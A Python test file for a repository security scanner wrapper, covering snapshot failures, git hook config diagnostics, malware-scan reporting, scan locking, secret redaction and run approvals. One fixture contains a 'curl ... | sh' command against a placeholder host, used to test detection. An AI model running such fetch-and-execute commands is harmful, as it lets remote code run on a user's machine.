"""Focused tests for wrapper scanner integration and reporting."""

from __future__ import annotations

import errno
import hashlib
import io
import json
import multiprocessing
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

from scanner import repository_security_scanner as repository_security
from scanner.repository_malware_scanner import RepositoryMalwareAssessment, RepositoryMalwareDetection
from scanner.repository_scanner import RepositoryScanResult
from scanner.repository_security_scanner import RepositorySecurityAssessment, RepositorySecurityFinding
from src.wrapper.approval import ApprovalManager
from src.wrapper.core import CommandWrapper
from src.wrapper.report import build_unified_report, classify_severity, render_json
from src.wrapper.scanners import ScannerOrchestrator, _serialized_scan
import src.wrapper.scanners as wrapper_scanners


def test_snapshot_copy_failure_reports_fixed_reason_without_paths_or_exception_text(
    monkeypatch, tmp_path,
):
    repository = tmp_path / "repo"
    repository.mkdir()
    (repository / "input.txt").write_text("input")
    destination = tmp_path / "snapshot"

    def fail_copy(*_args, **_kwargs):
        raise OSError(errno.EACCES, "permission denied at /private/repository/input.txt")

    monkeypatch.setattr(wrapper_scanners.shutil, "copyfile", fail_copy)
    try:
        wrapper_scanners._snapshot_repository(repository, destination)
    except wrapper_scanners._SnapshotFailure as exc:
        reason_code = exc.reason_code
        error_category = exc.error_category
    else:
        raise AssertionError("snapshot copy failure was not raised")

    failed = ScannerOrchestrator._failed_result(
        repository, "content-hash", time.monotonic(),
        ["Repository snapshot failed."], "snapshot_error",
        snapshot_failure_reason=reason_code,
        snapshot_failure_category=error_category,
    )
    report = build_unified_report(failed)

    assert reason_code == "snapshot_file_copy"
    assert error_category == "permission_denied"
    assert report["snapshot_failure_reason"] == "snapshot_file_copy"
    assert report["snapshot_failure_category"] == "permission_denied"
    assert report["coverage_complete"] is False
    assert all(
        report["scanner_status"][stage]["coverage_complete"] is False
        for stage in ("inventory", "malware", "security")
    )
    assert "/private" not in str(report)
    assert "permission denied" not in str(report)

    category_cases = (
        (errno.EPERM, "permission_denied"),
        (errno.ENOENT, "source_missing"),
        (errno.ENOSPC, "no_space"),
        (errno.EROFS, "read_only_filesystem"),
        (errno.EIO, "other_os_error"),
    )
    assert [
        wrapper_scanners._snapshot_error_category(OSError(code, "private detail"))
        for code, _expected in category_cases
    ] == [expected for _code, expected in category_cases]


def test_snapshot_failure_preserves_hook_assessment_or_names_missing_result():
    root = Path("/private/repository")
    started = time.monotonic()
    assessed = ScannerOrchestrator._failed_result(
        root, "content-hash", started, ["Repository snapshot failed."],
        "snapshot_error", snapshot_failure_reason="snapshot_file_copy",
        snapshot_failure_category="source_missing",
        hook_assessment=("incomplete", [], None, "git_environment_override", []),
    )
    report = build_unified_report(assessed)

    assert report["git_hook_config_coverage"] == "incomplete"
    assert report["git_hook_config_reason_code"] == "git_environment_override"
    assert report["coverage_complete"] is False

    discarded = ScannerOrchestrator._failed_result(
        root, "content-hash", started, ["Repository snapshot failed."],
        "snapshot_error", snapshot_failure_reason="snapshot_file_copy",
    )
    assert discarded["git_hook_config_reason_code"] == "assessment_result_discarded_snapshot_failure"
    not_attempted = ScannerOrchestrator._failed_result(
        root, "content-hash", started, ["Repository scan lock unavailable."],
        "scan_lock_error",
    )
    assert not_attempted["git_hook_config_reason_code"] == "assessment_not_attempted"


def test_snapshot_workspace_is_removed_after_snapshot_failure():
    workspace_path = None
    try:
        with wrapper_scanners._snapshot_workspace() as workspace:
            workspace_path = workspace
            raise wrapper_scanners._SnapshotFailure("snapshot_file_copy")
    except wrapper_scanners._SnapshotFailure as exc:
        assert exc.reason_code == "snapshot_file_copy"
    else:
        raise AssertionError("mocked snapshot failure was not raised")

    assert workspace_path is not None
    assert not workspace_path.exists()


def test_snapshot_workspace_cleanup_failure_does_not_mask_interrupt(monkeypatch, tmp_path):
    class FailingCleanup:
        name = str(tmp_path / "workspace")

        def __init__(self):
            self.called = False

        def __enter__(self):
            return self.name

        def cleanup(self):
            self.called = True
            raise OSError("private cleanup detail")

    temporary = FailingCleanup()
    monkeypatch.setattr(
        wrapper_scanners.tempfile, "TemporaryDirectory",
        lambda **_kwargs: temporary,
    )
    try:
        with wrapper_scanners._snapshot_workspace():
            raise KeyboardInterrupt
    except KeyboardInterrupt as interruption:
        assert interruption.__notes__ == [
            "Temporary snapshot cleanup failed (snapshot_cleanup)."
        ]
    else:
        raise AssertionError("snapshot cleanup masked the interrupt")
    assert temporary.called


def test_timed_out_scanner_keeps_real_workspace_until_worker_exits(tmp_path):
    worker_entered = threading.Event()
    release_worker = threading.Event()
    with wrapper_scanners.tempfile.TemporaryDirectory(
        prefix="linuxsecmonitor-wrapper-", dir=tmp_path,
    ) as workspace:
        workspace_path = Path(workspace)

        def held_worker():
            assert workspace_path.is_dir()
            worker_entered.set()
            release_worker.wait()
            return "worker-finished"

        with ThreadPoolExecutor(max_workers=1) as caller:
            bounded_future = caller.submit(
                wrapper_scanners._run_bounded, held_worker, 0.05,
            )
            try:
                assert worker_entered.wait(2)
                time.sleep(0.15)
                assert not bounded_future.done()
                assert workspace_path.is_dir()
            finally:
                release_worker.set()
            result, error = bounded_future.result(timeout=3)

        assert result is None
        assert error["status"] == "timeout"
        assert workspace_path.is_dir()

    assert not workspace_path.exists()


def test_diagnostic_review_includes_generated_paths_only_for_its_security_stage(monkeypatch, tmp_path):
    from src.wrapper import diagnostic_repository_review as diagnostic_review

    observed = []

    def mocked_scan(repository, *, include_generated=False):
        observed.append((repository, include_generated))
        return RepositorySecurityAssessment("completed", str(repository), coverage_complete=True)

    monkeypatch.setattr(diagnostic_review, "scan_repository_security", mocked_scan)
    result = diagnostic_review._scan_security_including_generated(tmp_path)

    assert result.coverage_complete is True
    assert observed == [(tmp_path, True)]


def test_unavailable_hook_reason_is_fixed_and_reported_without_changing_coverage(monkeypatch, tmp_path):
    repository = tmp_path / "private-repository"
    monkeypatch.setattr(repository_security, "_system_git_config_path", lambda: None)
    cases = [
        ({"HOME": "/private/home"}, (), lambda _path: None, "host_config_unavailable"),
    ]

    monkeypatch.setattr(
        repository_security, "_system_git_config_path", lambda: Path("/etc/gitconfig"),
    )
    cases.extend([
        ({"HOME": str(tmp_path), "GIT_CONFIG_NOSYSTEM": "true"},
         ("git", "--config-env"), lambda _path: b"[core]\n", "git_command_config_unavailable"),
        ({"HOME": str(tmp_path), "GIT_CONFIG_COUNT": "1"}, (),
         lambda _path: b"[core]\n", "git_environment_override"),
        ({"HOME": str(tmp_path), "GIT_CONFIG_NOSYSTEM": "maybe"}, (),
         lambda _path: b"[core]\n", "git_config_nosystem_invalid"),
        ({"HOME": str(tmp_path), "GIT_CONFIG_NOSYSTEM": "true"}, (),
         lambda _path: None, "local_config_unavailable"),
        ({"HOME": str(tmp_path)}, (),
         lambda _path: b"[core]\n", "system_config_unavailable"),
        ({"HOME": "relative", "GIT_CONFIG_NOSYSTEM": "true"}, (),
         lambda _path: b"[core]\n", "git_home_unavailable"),
        ({"HOME": str(tmp_path), "XDG_CONFIG_HOME": "relative",
          "GIT_CONFIG_NOSYSTEM": "true"}, (),
         lambda _path: b"[core]\n", "git_xdg_config_unavailable"),
        ({"HOME": str(tmp_path), "GIT_CONFIG_NOSYSTEM": "true"}, (),
         lambda _path: b"[]\n", "config_syntax_unsupported"),
        ({"HOME": str(tmp_path), "GIT_CONFIG_NOSYSTEM": "true"}, (),
         lambda _path: (_ for _ in ()).throw(OSError("private detail")), "assessment_error"),
    ])

    # Force the second system-config lookup to disappear after initial host
    # validation, exercising that independent unavailable condition.
    codes = []
    for environment, argv, reader, expected_code in cases:
        if expected_code == "host_config_unavailable":
            monkeypatch.setattr(
                repository_security, "_system_git_config_path", lambda: None,
            )
        elif expected_code == "system_config_unavailable":
            lookups = iter((Path("/etc/gitconfig"), None))
            monkeypatch.setattr(
                repository_security, "_system_git_config_path",
                lambda: next(lookups),
            )
        elif expected_code != "host_config_unavailable":
            monkeypatch.setattr(
                repository_security, "_system_git_config_path",
                lambda: Path("/etc/gitconfig"),
            )
        status, findings, fingerprint, reason_code, diagnostics = (
            repository_security._assess_git_hook_config_coverage_with_reason_impl(
                repository, argv=argv, environ=environment, config_reader=reader,
            )
        )
        assert (status, findings, fingerprint) == ("unavailable", [], None)
        assert reason_code == expected_code
        codes.append(reason_code)
        report = build_unified_report({
            "git_hook_config_coverage": status,
            "git_hook_config_reason_code": reason_code,
            "git_hook_config_diagnostics": diagnostics,
        })
        assert report["git_hook_config_coverage"] == "unavailable"
        assert report["git_hook_config_reason_code"] == expected_code

    assert len(codes) == 10
    assert "/private" not in str(report)


def test_hook_syntax_diagnostics_identify_each_config_source_category(monkeypatch, tmp_path):
    repository = tmp_path / "repo"
    local_path = repository / ".git" / "config"
    system_path = Path("/etc/gitconfig")
    home_path = tmp_path / ".gitconfig"
    xdg_path = tmp_path / "xdg" / "git" / "config"
    source_paths = {
        "local": local_path,
        "system": system_path,
        "home-global": home_path,
        "XDG-global": xdg_path,
    }
    monkeypatch.setattr(repository_security, "_system_git_config_path", lambda: system_path)
    environment = {
        "HOME": str(tmp_path), "XDG_CONFIG_HOME": str(tmp_path / "xdg"),
    }

    for source, source_path in source_paths.items():
        configs = {path: b"[core]\nrepositoryformatversion = 0\n" for path in source_paths.values()}
        configs[source_path] = b"[]\n"
        result = repository_security._assess_git_hook_config_coverage_with_reason_impl(
            repository, environ=environment,
            config_reader=lambda path, items=configs: items.get(Path(path)),
            hook_scanner=lambda _root: (_ for _ in ()).throw(
                AssertionError("unsupported syntax must stop before hook scanning")
            ),
        )
        assert result[0] == "unavailable"
        assert result[3] == "config_syntax_unsupported"
        assert result[4] == [{
            "source": source,
            "outcome": "unsupported_syntax",
            "syntax_category": "unsupported_section_form",
        }]

    configs = {path: b"[core]\nrepositoryformatversion = 0\n" for path in source_paths.values()}
    configs[local_path] = b"[extensions]\nworktreeConfig = true\n"
    result = repository_security._assess_git_hook_config_coverage_with_reason_impl(
        repository, environ=environment,
        config_reader=lambda path: configs.get(Path(path)),
        hook_scanner=lambda _root: (_ for _ in ()).throw(
            AssertionError("worktree config must stop before hook scanning")
        ),
    )
    assert result[4] == [{
        "source": "local", "outcome": "worktree_config_present",
        "syntax_category": "worktree_config_setting",
    }]


def test_hook_config_diagnostic_report_serialization_is_allowlisted():
    report = build_unified_report({
        "coverage_complete": False,
        "git_hook_config_coverage": "unavailable",
        "git_hook_config_reason_code": "config_syntax_unsupported",
        "git_hook_config_diagnostics": [
            {"source": "local", "outcome": "unsupported_syntax",
             "syntax_category": "unsupported_section_form"},
            {"source": "XDG-global", "outcome": "worktree_config_present",
             "syntax_category": "worktree_config_setting"},
            {"source": "/private/path", "outcome": "password=secret",
             "syntax_category": "raw config line"},
            {"source": "system", "outcome": "unsupported_syntax",
             "syntax_category": "password=secret"},
        ],
    })

    assert report["git_hook_config_coverage"] == "unavailable"
    assert report["coverage_complete"] is False
    assert report["git_hook_config_diagnostics"] == [
        {"source": "local", "outcome": "unsupported_syntax",
         "syntax_category": "unsupported_section_form"},
        {"source": "XDG-global", "outcome": "worktree_config_present",
         "syntax_category": "worktree_config_setting"},
    ]
    serialized = render_json(report)
    assert "/private" not in serialized
    assert "secret" not in serialized
    assert "raw config line" not in serialized


def test_synthetic_git_config_bytes_produce_fixed_syntax_categories(monkeypatch, tmp_path):
    repository = tmp_path / "repo"
    local_path = repository / ".git" / "config"
    monkeypatch.setattr(
        repository_security, "_system_git_config_path", lambda: Path("/etc/gitconfig"),
    )
    cases = (
        (b"[core\n", "unsupported_section_form"),
        (b"[core]\nbad key = value\n", "unsupported_key_form"),
        (b"[core]\npath = foo\\bar\n", "unsupported_value_escape"),
        (b"[core]\npath = foo # comment\n", "unsupported_comment_form"),
        (b'[core]\npath = "quoted"\n', "unsupported_value_quoting"),
    )

    for config_data, category in cases:
        assessment = repository_security._assess_git_hook_config_coverage_with_reason_impl(
            repository,
            environ={"HOME": str(tmp_path), "GIT_CONFIG_NOSYSTEM": "true"},
            config_reader=lambda path, data=config_data: data if Path(path) == local_path else None,
            hook_scanner=lambda _root: (_ for _ in ()).throw(
                AssertionError("unsupported syntax must stop before hook scanning")
            ),
        )
        assert assessment[0] == "unavailable"
        assert assessment[3] == "config_syntax_unsupported"
        assert assessment[4] == [{
            "source": "local", "outcome": "unsupported_syntax",
            "syntax_category": category,
        }]


def test_unsupported_config_diagnostic_flows_from_producer_through_orchestrator_fields_to_report(
    monkeypatch, tmp_path,
):
    repository = tmp_path / "repo"
    local_config = repository / ".git" / "config"
    monkeypatch.setattr(
        repository_security, "_system_git_config_path", lambda: Path("/etc/gitconfig"),
    )

    def read_config(path):
        if Path(path) == local_config:
            return b"[]\n"
        return None

    assessment = repository_security._assess_git_hook_config_coverage_with_reason_impl(
        repository,
        environ={"HOME": str(tmp_path), "GIT_CONFIG_NOSYSTEM": "true"},
        config_reader=read_config,
        hook_scanner=lambda _root: (_ for _ in ()).throw(
            AssertionError("unsupported config must stop before hook scanning")
        ),
    )
    scan_result = wrapper_scanners._hook_assessment_fields(assessment)
    report = build_unified_report({
        **scan_result,
        "coverage_complete": False,
        "inventory": {"coverage_complete": True},
        "malware": {"coverage_complete": True},
        "security": {"coverage_complete": True},
    })

    assert report["git_hook_config_coverage"] == "unavailable"
    assert report["git_hook_config_reason_code"] == "config_syntax_unsupported"
    assert report["git_hook_config_diagnostics"] == [
        {
            "source": "local", "outcome": "unsupported_syntax",
            "syntax_category": "unsupported_section_form",
        },
    ]
    assert report["coverage_complete"] is False


def _hold_scan_lock(entered, release):
    with _serialized_scan():
        entered.set()
        release.wait(10)


def test_report_preserves_verified_hook_coverage_separately():
    scan = {
        "coverage_complete": True,
        "git_hook_config_coverage": "complete",
        "git_hook_config_fingerprint": "a" * 64,
        "inventory": {"status": "completed", "coverage_complete": True},
        "malware": {"status": "no_detection", "coverage_complete": True},
        "security": {"status": "completed", "coverage_complete": True},
    }
    report = build_unified_report(scan)
    assert report["coverage_complete"] is True
    assert report["git_hook_config_coverage"] == "complete"


def test_orchestrator_checks_hook_config_on_original_repository(tmp_path, monkeypatch):
    repo = tmp_path / "repo"
    repo.mkdir()
    checked = []
    monkeypatch.setattr(
        "src.wrapper.scanners.assess_git_hook_config_coverage_with_reason",
        lambda root, **_kwargs: checked.append(root) or (
            "incomplete", [], None, "hook_config_redirect_unresolved", [],
        ),
    )
    orchestrator = ScannerOrchestrator(
        inventory_scanner=lambda _: RepositoryScanResult("completed", "inventory", coverage_complete=True),
        malware_scanner=lambda _: RepositoryMalwareAssessment("no_detection", coverage_complete=True),
        security_scanner=lambda _: RepositorySecurityAssessment("completed", "security", coverage_complete=True),
    )

    result = orchestrator.scan(repo)
    assert checked == [repo.resolve()]
    assert result["git_hook_config_coverage"] == "incomplete"
    assert build_unified_report(result)["git_hook_config_coverage"] == "incomplete"


def test_generated_python_cache_exclusions_do_not_block_wrapper_scan(tmp_path, monkeypatch):
    repo = tmp_path / "repo"
    cache = repo / "src" / "__pycache__"
    cache.mkdir(parents=True)
    (repo / "src" / "module.py").write_text("value = 1\n", encoding="utf-8")
    (cache / "module.cpython-314.pyc").write_bytes(b"generated bytecode")
    monkeypatch.setattr(
        "src.wrapper.scanners.assess_git_hook_config_coverage_with_reason",
        lambda _root, **_kwargs: (
            "complete", [], "a" * 64, "complete", [],
        ),
    )
    orchestrator = ScannerOrchestrator(
        malware_scanner=lambda _root: RepositoryMalwareAssessment(
            "no_detection", coverage_complete=True,
        ),
    )

    result = orchestrator.scan(repo)

    assert result["coverage_complete"] is True
    assert result["security"]["coverage_complete"] is True
    assert result["security"]["generated_paths_excluded"] == 1
    assert result["security"]["status"] == "completed"


def complete(name):
    return RepositoryScanResult(status="completed", repository_path=name,
                                coverage_complete=True) if name.endswith("inventory") else None


def test_scanner_success_and_parallel_limit(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "safe.txt").write_text("safe\n")
    orchestrator = ScannerOrchestrator(
        inventory_scanner=lambda _: RepositoryScanResult("completed", str(repo), coverage_complete=True),
        malware_scanner=lambda _: RepositoryMalwareAssessment("no_detection", repository_path=str(repo), coverage_complete=True),
        security_scanner=lambda _: RepositorySecurityAssessment("completed", str(repo), coverage_complete=True),
    )
    result = orchestrator.scan(repo)
    assert result["coverage_complete"] is True
    assert result["repository_content_hash"]
    assert result["scan_duration_seconds"] >= 0


def test_scanner_failure_timeout_and_incomplete(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()

    def timeout(_):
        time.sleep(1)

    orchestrator = ScannerOrchestrator(
        timeout_seconds=0.01,
        inventory_scanner=lambda _: RepositoryScanResult("completed", str(repo), coverage_complete=True),
        malware_scanner=timeout,
        security_scanner=lambda _: RepositorySecurityAssessment("completed", str(repo), coverage_complete=True),
    )
    result = orchestrator.scan(repo)
    assert result["coverage_complete"] is False
    assert "deadline" in " ".join(result["malware"]["errors"]).lower()
    assert "not a hard upper bound" in " ".join(result["malware"]["limitations"]).lower()
    report = build_unified_report(result)
    assert report["scanner_status"]["malware"]["reason_code"] == "timeout"


def test_stage_reason_codes_propagate_without_exposing_scanner_details():
    # Keep this diagnostic path pure: the developer test runner selects this
    # node and must not perform repository snapshotting or invoke scanners.
    scan = {
        "coverage_complete": False,
        "repository": "/private/repository/path",
        "inventory": {
            "status": "incomplete", "coverage_complete": False,
            "reason_code": "filesystem_read_error",
            "errors": ["Could not read /private/repo/file: password=hidden-value"],
        },
        "malware": {
            "status": "error", "coverage_complete": False,
            "reason_code": "timeout",
            "errors": ["ClamAV timed out for /private/repo"],
        },
        "security": {
            "status": "incomplete", "coverage_complete": False,
            "reason_code": "size_limit",
            "limitations": ["Static review total-byte limit reached at /private/repo"],
        },
        "git_hook_config_coverage": "complete",
        "git_hook_config_fingerprint": "a" * 64,
    }
    report = build_unified_report(scan)
    reason = CommandWrapper._inspection_block_reason(report)

    assert reason == (
        "repository inspection is incomplete "
        "(inventory=filesystem_read_error; malware=timeout; security=size_limit)"
    )
    assert "/private" not in reason
    assert "hidden-value" not in reason


def test_report_exposes_bounded_clamav_limit_skip_diagnostics_without_output():
    scan = {
        "coverage_complete": False,
        "malware": {
            "status": "incomplete", "coverage_complete": False,
            "reason_code": "size_limit", "detections": [],
            "limitations": ["ClamAV reported content that exceeded a scan limit."],
            "skipped_entry_details": [
                {"path": "archive/data.zip", "reason": "clamav_scan_limit",
                 "alert_code": "heuristics_limits_exceeded"},
                {"path": "../outside", "reason": "clamav_scan_limit"},
                {"path": "source.py", "reason": "unknown_reason"},
                {"path": "x" * 513, "reason": "clamav_scan_limit"},
            ],
            "raw_output": "archive/data.zip: raw scanner detail",
        },
        "inventory": {"status": "completed", "coverage_complete": True},
        "security": {"status": "completed", "coverage_complete": True},
    }

    report = build_unified_report(scan)

    assert report["malware_skip_diagnostics"] == [
        {"path": "archive/data.zip", "reason": "clamav_scan_limit",
         "alert_code": "heuristics_limits_exceeded"},
    ]
    assert report["scanner_status"]["malware"]["coverage_complete"] is False
    rendered = render_json(report)
    assert "raw scanner detail" not in rendered
    assert "raw_output" not in rendered


def test_report_drops_unrecognized_clamav_alert_code():
    report = build_unified_report({
        "coverage_complete": False,
        "malware": {
            "status": "incomplete", "coverage_complete": False,
            "skipped_entry_details": [{
                "path": "source.py", "reason": "clamav_scan_limit",
                "alert_code": "private-output",
            }],
        },
    })

    assert report["malware_skip_diagnostics"] == [
        {"path": "source.py", "reason": "clamav_scan_limit"},
    ]


def test_concurrent_orchestrators_serialize_full_scans(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    started = threading.Event()
    release = threading.Event()
    guard = threading.Lock()
    active = 0
    maximum = 0

    def malware(_):
        nonlocal active, maximum
        with guard:
            active += 1
            maximum = max(maximum, active)
        started.set()
        assert release.wait(3)
        with guard:
            active -= 1
        return RepositoryMalwareAssessment("no_detection", coverage_complete=True)

    def build_scanner():
        return ScannerOrchestrator(
            inventory_scanner=lambda _: RepositoryScanResult("completed", "inventory", coverage_complete=True),
            malware_scanner=malware,
            security_scanner=lambda _: RepositorySecurityAssessment("completed", "security", coverage_complete=True),
        )

    with ThreadPoolExecutor(max_workers=2) as pool:
        first = pool.submit(build_scanner().scan, repo)
        assert started.wait(2)
        second = pool.submit(build_scanner().scan, repo)
        time.sleep(0.1)
        release.set()
        assert first.result(timeout=5)["coverage_complete"] is True
        assert second.result(timeout=5)["coverage_complete"] is True
    assert maximum == 1


def test_separate_processes_serialize_scan_lock(tmp_path, monkeypatch):
    monkeypatch.setattr("src.wrapper.scanners.SCAN_LOCK_DIRECTORY", tmp_path)
    context = multiprocessing.get_context("fork")
    first_entered = context.Event()
    second_entered = context.Event()
    release_first = context.Event()
    first = context.Process(target=_hold_scan_lock, args=(first_entered, release_first))
    second = context.Process(target=_hold_scan_lock, args=(second_entered, release_first))

    first.start()
    try:
        assert first_entered.wait(3)
        second.start()
        assert not second_entered.wait(0.2)
    finally:
        release_first.set()
        first.join(5)
        if second.pid is not None:
            second.join(5)
        if first.is_alive():
            first.terminate()
            first.join(2)
        if second.is_alive():
            second.terminate()
            second.join(2)

    assert first.exitcode == 0
    assert second.exitcode == 0
    assert second_entered.is_set()


def test_malware_detection_and_modification_invalidation(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    detection = RepositoryMalwareDetection("Eicar-Test-Signature", "payload.txt")
    orchestrator = ScannerOrchestrator(
        inventory_scanner=lambda _: RepositoryScanResult("completed", str(repo), coverage_complete=True),
        malware_scanner=lambda _: RepositoryMalwareAssessment(
            "detected", repository_path=str(repo), coverage_complete=True,
            detections=[detection]),
        security_scanner=lambda _: RepositorySecurityAssessment("completed", str(repo), coverage_complete=True),
    )
    scan = orchestrator.scan(repo)
    report = build_unified_report(scan)
    assert report["malware_findings"][0]["severity"] == "CRITICAL"

    (repo / "changed.txt").write_text("change")
    scan = dict(scan)
    scan["repository_changed_during_scan"] = True
    scan["coverage_complete"] = False
    assert build_unified_report(scan)["coverage_complete"] is False


def test_severity_json_and_secret_redaction(tmp_path):
    finding = RepositorySecurityFinding("demo", "HIGH", "app.py", "password=hunter2", "review")
    scan = {
        "repository": str(tmp_path),
        "repository_content_hash": "abc",
        "coverage_complete": True,
        "inventory": {"status": "completed", "coverage_complete": True},
        "malware": {"status": "no_detection", "coverage_complete": True, "detections": [], "limitations": []},
        "security": {"status": "completed", "coverage_complete": True, "findings": [finding], "limitations": []},
    }
    report = build_unified_report(scan)
    assert classify_severity({"severity": "medium"}) == "MEDIUM"
    assert "[REDACTED]" in json.dumps(report)
    assert "hunter2" not in json.dumps(report)
    assert json.loads(render_json(report))["repository_content_hash"] == "abc"


def test_static_finding_match_metadata_reaches_report_without_matched_text():
    source = b"#!/bin/sh\ncurl https://example.invalid/bootstrap.sh | sh\n"
    findings = []
    error = repository_security._analyze_file("fixture.sh", source, findings, set())
    assert error is None
    finding_object = next(
        finding for finding in findings
        if finding.rule_id == "download-piped-to-shell"
    )

    finding = finding_object.to_dict()
    match_start = source.index(b"curl")
    match_end = source.index(b"\n", match_start)
    assert finding["file_sha256"] == hashlib.sha256(source).hexdigest()
    assert finding["start_byte"] == match_start
    assert finding["end_byte"] == match_end
    assert finding["start_line"] == finding["end_line"] == 2

    security = RepositorySecurityAssessment(
        "requires_review", "/repo", findings=[finding_object],
        coverage_complete=True,
    ).to_dict()
    report = build_unified_report({
        "repository": "/repo",
        "coverage_complete": True,
        "inventory": {"status": "completed", "coverage_complete": True},
        "malware": {
            "status": "no_detection", "coverage_complete": True,
            "detections": [], "limitations": [],
        },
        "security": security,
    })
    result = report["findings"][0]
    assert result["file_sha256"] == hashlib.sha256(source).hexdigest()
    assert (result["start_byte"], result["end_byte"]) == (match_start, match_end)
    assert (result["start_line"], result["end_line"]) == (2, 2)
    assert report["coverage_complete"] is True
    rendered = render_json(report)
    assert "curl https://example.invalid/bootstrap.sh | sh" not in rendered
    assert "example.invalid" not in rendered


def test_run_approval_single_use_expiry_and_binding(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    terminal = io.StringIO("RUN\n")
    clock = iter([1000.0, 1000.0, 1001.0, 1301.0])
    manager = ApprovalManager(ttl_seconds=300, clock=lambda: next(clock))
    record = manager.request_approval(
        repository_content_hash="hash",
        argv=("git", "checkout", "main"),
        working_directory=repo,
        config_hash="config",
        scanner_versions={"security": "1"},
        malware_db_version="db",
        report={"coverage_complete": True},
        terminal=terminal,
    )
    identity = dict(repository_content_hash="hash", argv=("git", "checkout", "main"),
                    working_directory=repo, config_hash="config",
                    scanner_versions={"security": "1"}, malware_db_version="db")
    assert record is not None
    assert manager.validate(record, **identity)
    assert manager.consume(record, **identity)
    assert not manager.consume(record, **identity)

    manager2 = ApprovalManager(ttl_seconds=1, clock=lambda: 10)
    terminal2 = io.StringIO("RUN\n")
    expired = manager2.request_approval(repository_content_hash="hash", argv=("git", "status"),
        working_directory=repo, config_hash="config", scanner_versions={}, malware_db_version="db",
        terminal=terminal2)
    manager2.clock = lambda: 12
    assert not manager2.validate(expired, repository_content_hash="hash", argv=("git", "status"),
                                 working_directory=repo, config_hash="config",
                                 scanner_versions={}, malware_db_version="db")


def test_approval_cancellation_eof_and_interrupt(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    common = dict(repository_content_hash="hash", argv=("git", "status"), working_directory=repo,
                  config_hash="config", scanner_versions={}, malware_db_version="db",
                  report={"coverage_complete": True})
    assert ApprovalManager().request_approval(terminal=io.StringIO("no\n"), **common) is None
    assert ApprovalManager().request_approval(terminal=io.StringIO(""), **common) is None

    class Interrupted(io.StringIO):
        def readline(self, *args):
            raise KeyboardInterrupt

    assert ApprovalManager().request_approval(terminal=Interrupted(), **common) is None
